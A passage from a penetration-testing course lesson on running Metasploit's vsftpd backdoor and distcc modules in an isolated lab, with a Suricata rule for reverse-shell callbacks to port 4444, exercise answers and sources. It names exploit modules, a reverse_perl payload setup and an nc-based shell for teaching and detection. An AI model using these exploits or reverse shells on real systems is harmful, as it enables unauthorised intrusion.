Sat Dec  5 15:54:07 2026 [pid 4673] CONNECT: Client "10.66.6.101"

===================================================================
```

Expected: the whole session as text. The target opened this connection, so here the pieces with an indented size are Kali's commands and the others are the target's answers. List the commands in order. The first one, an `echo` of a random word, is not in `vsftpd.rc`: what does it look like it is for, and what would this stream show if the payload had been one of the `ssl` ones from the payload list?

**Part 2: A rule that doesn't read the payload**

Purpose: write a detection that survives encryption, and see what it costs.

Do: alert when a lab machine starts a connection out to port 4444.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Write callback.rules: a lab server that starts a connection out to port 4444 (a packet whose only TCP flag is SYN)
cat > callback.rules <<'EOF'
alert tcp $HOME_NET any -> any 4444 (msg:"NSLAB lab host opens a connection out to port 4444"; flags:S; classtype:trojan-activity; sid:1000705; rev:1;)
EOF
# Start with an empty log folder
rm -rf out-cb && mkdir out-cb
# Run Suricata with only this rule
suricata -r msf-run.pcap -S callback.rules -l out-cb/ -k none > suricata-cb-screen.txt 2>&1
# Print each alert: source, destination and port
jq -r 'select(.event_type == "alert") | [.src_ip, .dest_ip, .dest_port] | @tsv' out-cb/eve.json
```

```text
10.66.6.100	10.66.6.101	4444
```

Expected: one alert, the target calling Kali. This rule never looks inside a packet. Name one way an attacker makes it miss by changing a single option in the console, and say what a rule that looks for "a server starting any outbound connection" would need to know about your network to be usable.

**Part 3: Fill in the review table**

Purpose: turn [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4)'s paper review into the record of a real run.

Do: copy the six questions from the review table in [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4)'s Metasploit section and answer each for the vsftpd run in this lesson, from `scope.txt` and the output above. Add a seventh row: how the target was returned to a known state.

Expected: six answers that name the target address, the module, the payload you chose and why, the one session and its closing, and what the payload created. No row may say "unknown".

**Part 4: A session with less privilege (optional, lab VMs)**

Purpose: see that a session's power is the account of the service it came through.

Do: with both VMs running and the target restored to its clean snapshot, copy `distcc.rc` to `distcc2.rc`, replace the payload line with `set PAYLOAD cmd/unix/reverse_perl`, replace the `set CMD id` line with `set LHOST` and `set LPORT` lines as in `vsftpd.rc`, change `run` to `run -z`, and add `sessions -i 1 -c "id"` and `sessions -K` before `vulns`. Run it, then power the target off and restore its snapshot.

Expected: a command shell session, and `id` answering `uid=1(daemon)`. Say which files on the target that account could not read or change that root could.

## Summary

- Metasploit is a console and a library of modules: auxiliary modules gather data, exploit modules use a flaw, payloads run on the target afterward, and post modules work through a session.
- A workspace keeps one engagement's hosts, services and findings together in the database; `db_nmap` and scanner modules fill it, and `hosts`, `services` and `vulns` read it.
- Before `run`, read `info` and `show options`, choose the payload yourself, and know what `check` will do: Appears comes from a banner, Vulnerable from using the flaw, and Unknown is not Safe.
- A reverse shell has the target connect back to a handler on your machine; a session is a connection to manage and close, not permission.
- Resource scripts make a run repeatable, which is what lets the same test be rerun after the fix.
- The abused services logged almost nothing, while the process list, a new listening port and the capture showed everything; rules written from that evidence covered the cause, and a stock rule set caught only the operator's `id`.
- Tampered software is fixed by replacing it with a verified build, and an open service by limiting who may reach it; either fix is closed only when the original run fails.

### Key terms

- **Workspace:** A named compartment in Metasploit's database that keeps one engagement's hosts, services and findings apart from another's.
- **Auxiliary module:** A Metasploit module that gathers data or performs an administrative task without exploiting anything, such as a version scanner.
- **Resource script:** A text file of console commands, one per line, that `msfconsole` runs in order so that a run can be repeated exactly.
- **Reverse shell:** A payload shape in which the target opens a connection back to the tester's machine and attaches a command shell to it.
- **Handler:** The part of the console that listens for a payload's connection and turns it into a session.
- **Check code:** The answer a module's check gives about a target, such as Appears, Vulnerable, Safe or Unknown.

## Check your answers

1. **An auxiliary module; nothing a client couldn't.** It connected to port 21 and read the banner the server sends to everyone. It exploited nothing.
2. **To prove the lab is closed before sending anything.** With no default route, nothing Kali sends can reach a machine outside 10.66.6.0/24; a default route means a cable is plugged in that shouldn't be.
3. **`workspace -a` with a new name.** Everything recorded after that belongs to the new workspace, and `workspace nslab` brings this lab's data back.
4. **The vsftpd check read the banner; the distcc check ran a command.** Appears is an inference from a version string. Vulnerable needs hard evidence, and the capture shows the check's `echo` job being run by the target.
5. **The target's connection has nowhere to arrive.** A reverse payload calls `LHOST` on `LPORT`; if the handler listens on a different address or port, the shell connects to nothing, or to the wrong place.
6. **To leave less on the target, and from `show options`.** The default would fetch a program over HTTP and store it on the target; its option list said so before anything ran.
7. **It records what its authors chose to record, and the backdoor wasn't one of those things.** Detection needs sources the abused program doesn't control: the process list, listening ports and the network.
8. **The connection from 10.66.6.100 out to 10.66.6.101 port 4444.** A server that only ever answers suddenly started a connection to the tester, seven milliseconds after the backdoor port was used. The stream behind it holds root's commands.
9. **1000701 and 1000702 still alert; 1000703 and ET Open's 2100498 don't.** The first two match the trigger and the backdoor's port. The other two match the text `uid=0(root)`, which only crosses the wire if someone asks for it.
10. **The flaw is in the program's code, not in a setting; the lab switched the service off.** A real fix replaces the program with a build whose signature verifies.
11. **The module's check, rerun, still answered vulnerable.** The service script ignored the file. A finding closes on a failed retest, not on a changed setting.
12. **Unknown means the module couldn't decide.** A refused or reset connection has many causes. The lesson closed the findings on the evidence together: port 21 closed, the option distccd was started with, and the same runs producing no shell and no output.

**Try it answers.**

1. The real run printed five commands from Kali: an `echo` of a random word, `id`, the `ps` line, the `netstat` line and the `tail` line, each followed by the target's answer. **The echo looks like the console's own test that a working shell is on the other end: it sends a random word and waits to see it come back. With an `ssl` payload the stream would be encrypted bytes, and neither the commands nor `uid=0(root)` could be read or matched.**
2. The real run printed one alert, 10.66.6.100 to 10.66.6.101 port 4444. **Setting a different `LPORT` makes the rule miss. A rule for any outbound connection from a server needs a list of what each server is supposed to call, such as update mirrors, DNS and time servers, or it will alert all day.**
3. **For example: target 10.66.6.100 only, from `scope.txt`; module `exploit/unix/ftp/vsftpd_234_backdoor`, named in the scope; behavior read from `info`, `show options` and the check before the run; one command shell session, closed with `sessions -K`; the payload made a named pipe in `/tmp`, started `nc` and removed the pipe, and the backdoor left a shell listening on port 6200; no elevation was used to get past an error. Seventh row: the target was powered off and restored to its clean snapshot, so nothing from the run had to be hunted down by hand.**
4. The course ran this in an earlier pass on December 5, 2026, and `id` answered `uid=1(daemon)`. **That account can't read root-only files such as `/etc/shadow` or change system files and services; root can.**

## Sources and further reading

Sources and facts checked as of December 5, 2026. The web pages below were read again on December 21, 2026, and every tool fact was read from the tool on the course's machines.

- Chris Evans, [Alert: vsftpd download backdoored](https://scarybeastsecurity.blogspot.com/2011/07/alert-vsftpd-download-backdoored.html) (July 2011): the alert on July 3, the smiley trigger, the unobfuscated code, the bad signature, the altered file's hash and the move to a more trusted host.
- Rapid7, [Metasploitable 2 exploitability guide](https://docs.rapid7.com/metasploit/metasploitable-2-exploitability-guide/): the services on the image, the vsftpd backdoor's shell on port 6200, and the module names for distcc and others. Rapid7's module pages for [vsftpd_234_backdoor](https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor/) and [distcc_exec](https://www.rapid7.com/db/modules/exploit/unix/misc/distcc_exec/): descriptions, dates and CVE references.
- Metasploit documentation: [Using Metasploit](https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html) (module kinds, `search`, `use`, options, `run`), [Metasploit database support](https://docs.metasploit.com/docs/using-metasploit/intermediate/metasploit-database-support.html) (`db_nmap`, `hosts`, `services`, `vulns`, `workspace`, `db_status`) and [How to write a check method](https://docs.metasploit.com/docs/development/developing-modules/guides/how-to-write-a-check-method.html) (the check codes and the automatic check).
- Rapid7, [Resource Scripts](https://docs.rapid7.com/metasploit/resource-scripts/) and [Metasploit tips and tricks](https://www.rapid7.com/blog/post/2020/12/23/metasploit-tips-and-tricks-for-haxmas-2020-2/): `makerc` and the startup script in `~/.msf4`.
- Metasploit Framework 6.4.135 on Kali 2026.1, read on December 5, 2026: `search`, `info` and `show options` for the two exploit modules, `show payloads`, and the help text of `workspace`, `hosts`, `services`, `sessions`, `search`, `makerc`, `resource`, `setg` and `vulns`; `msfvenom --help`.
- distcc, [security notes](https://sources.debian.org/data/main/d/distcc/3.4%2Breally3.4-13/doc/web/security.html) as shipped in Debian's distcc source, and the [distccd manual page](https://man.archlinux.org/man/distccd.1.en.txt): who can run commands, `--allow`, and the refusal to start without it since version 3.0.
- Suricata 7.0.3 in WSL2 Ubuntu 24.04, read on December 5, 2026: `suricata --help` for `-r`, `-S`, `-l` and `-k`, and `suricata --list-keywords` for `content`, `depth`, `dsize`, `flow` and `tcp.flags`.
- MITRE ATT&CK: [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/), [T1059.004 Unix Shell](https://attack.mitre.org/techniques/T1059/004/) and [T1195.002 Compromise Software Supply Chain](https://attack.mitre.org/techniques/T1195/002/).

---

Previous: [Bug bounty and disclosure](22-06_bug-bounty-and-disclosure.md) (Lesson 22.6)

[Module 22 overview](00_Module_overview.md)

Next: [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8)
